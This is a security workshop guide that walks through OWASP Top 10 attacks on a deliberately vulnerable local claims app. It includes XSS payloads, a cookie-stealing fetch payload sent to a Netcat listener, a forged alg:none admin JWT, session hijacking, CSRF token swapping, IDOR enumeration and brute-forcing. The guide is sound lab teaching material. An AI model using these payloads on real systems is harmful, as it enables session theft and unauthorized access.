
# Advanced Web Threats Workshop (OWASP TOP 10:2025)
    "This is for educational purposes only. Test local and never without permission."

 Requirements: Burp Suite Community, Docker, Netcat, and a cloned repo (https://github.com/d-velopr/cc14-vulnerable-app)
 1. run `docker-compose up --build` inside the application's root directory.
 2. Open Burp Suite + Burp Proxy Browser and navigate to http://localhost:3000
 3. Explore the application

# A01: Broken Access Control

1. Attempt to access one of Bob's claims as Alice
* Replace Alice's AuthToken with Bob's 

2. Attempt to view all users as a non-admin user
* Replace the Basic User AuthToken with Admin Auth Token

3. Test IDOR
* In the repeater: GET /api/claims/999 (change ID). Send the request to the intruder and enumerate a payload attack (e.g claims/§999§)

# A02: Security Misconfiguration

1. Attempt to view leaked server information
* View Proxy > HTTP History > Method - Every 200 status requests contain: 
    X-Powered-By: Express 4.18 → Leaks framework + version.
    Server: ClaimManager/1.0 → Custom app name/version.
- Attackers use this to find CVEs (exg CVE-2022-XXXX) for Express, then craft targeted payloads.

2. run `searchsploit express 4.18` or search 'express 4.18 vulnerabilities' and check for exploit-DB for known issues.

3. Attempt to trigger a verbose error → in the repeater: GET /api/search?q='
* This triggers status code 200 || info leak in 500 responses (path, SQL errors)

# A03: Software Supply Chain Failures

    # The backend uses old/vulnerable jsonwebtoken@8.5.1 (known alg:none bypass + other CVEs).

1. Attempt privilege escalation via alg:none
* In Burp → Proxy → HTTP history → /api/login POST response → copy the active authToken
  - Right-click that login request → Send to Repeater
  - In Repeater change the request body to valid creds but add header:
  - "Authorization":"Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJpZCI6MSwidXNlcm5hbWUiOiJhZG1pbiIsInJvbGUiOiJhZG1pbiJ9".(JWT with alg:"none" + base64 payload for admin — no signature)
  - Send → if it accepts → you bypassed auth → privilege escalation.

2. run `npm list jsonwebtoken` inside backend container or host if local.
   run `searchsploit jsonwebtoken` # Search for old version vulns.

# A04: Cryptographic Failures

1. Attempt to view plaintext password
*  Proxy history → see POST /api/login body has plaintext password.

2. View cookie settings
* httpOnly:false → XSS can steal it.
* cookie Secure:false → MITM possible.

# A05: Injection /XSS - Cross Site Scripting

    # In A Seperate Web Browser

1. Find a form that is xss vulnerable by submitting and triggering the following payloads: <!--
    '<script>alert(1)</script>' || '<img src=x onerror="alert('alert')">' || `<script>alert(document.cookie)</script>` || `<img src=x onerror=alert(1)>"><script>alert(1)</script>`
    -->
   - Triggering these payload should cause a pop-up to appear with the text "alert".
   * + Create New Claim > Description Field

2. Submit a payload by adding a claim to all-claims so when the admin views it, it will trigger their browser to connect to your Netcat listener.
   * Add <!-- <img src=x onerror="fetch('http://localhost:4444/steal?cookie=' + document.cookie)"/> --> to a new claim's description field and submit.
   * Bonus: try <!-- <img src=x onerror="fetch('http://localhost:4444/steal?cookie='+encodeURIComponent(document.cookie))"> --> for extra visibility.

3. Use Netcat `nc -lvnp 4444` to listen for the incoming requests.

4. Login as an admin and navigate to View All Claims page; this will trigger the payload. 
   * View the request and admin AuthToken (cookie) in the Netcat listener.
    
    # Burp Suite Browser

5. Log in as Alice and Navigate to Proxy > Match and Replace (HTTP, not websocket) to add a new rule: Replace
   any header containing Alice's token with the stolen Admin AuthToken(cookie).
   * Match: *Insert Alice AuthToken* | Replace: *Insert Admin AuthToken* , click ok.

6. Refresh the browser while logged in as Alice and observe you are now the admin (Session Hi-Jacking!).

# /CSRF - Cross Site Request Forgery

1. While logged in as any user, open the included csrf-attack.html in a new tab within the same Burp Suite browser.
   - Run `python3 -m http.server 8000` in the apps root directory and navigating to http://localhost:8000/csrf-attack.html (Burp Suite's Browser). 
   - Be sure to read and modify csrf-attack.html for a more tailored attack (Auto-Submit).

2. After visiting http://localhost:8000/csrf-attack.html, Use Burp Suite's Proxy Intercepter to modify the request, click Execute CSRF Attack(Auto Submit)
   to trigger a request interception, and then before forwarding the request: replace the AuthToken with a stolen AuthToken from any other user. 

3. Log in as the admin and view all claims

# A06: Insecure Design

1. Attempt to create claim with amount: -500 → if backend allows negative → financial logic flaw.
*  Status Code : 200

# A07: Authentication Failures

1. Attempt brute force attack → use Burp Intruder on /api/login with password list → no lockout → succeeds.

# A08: Software or Data Integrity Failures

- Ties to alg:none + old jsonwebtoken. Already covered in A03 — cross-reference.

# A09: Security Logging and Alerting Failures

1. Attempt to trigger errors (bad SQL/invalid JWT) and then check docker logs: run `docker-compose logs backend`
- Full stack traces leaked (dev mode) + No alerting → no SIEM-like reaction.

# A10: Mishandling of Exceptional

1. In Repeater: POST /api/claims with missing title/amount → see generic vs leaked error.

2. Attempt to force DB error: /api/search?q=invalid syntax → 500 leaks path/SQLite version.
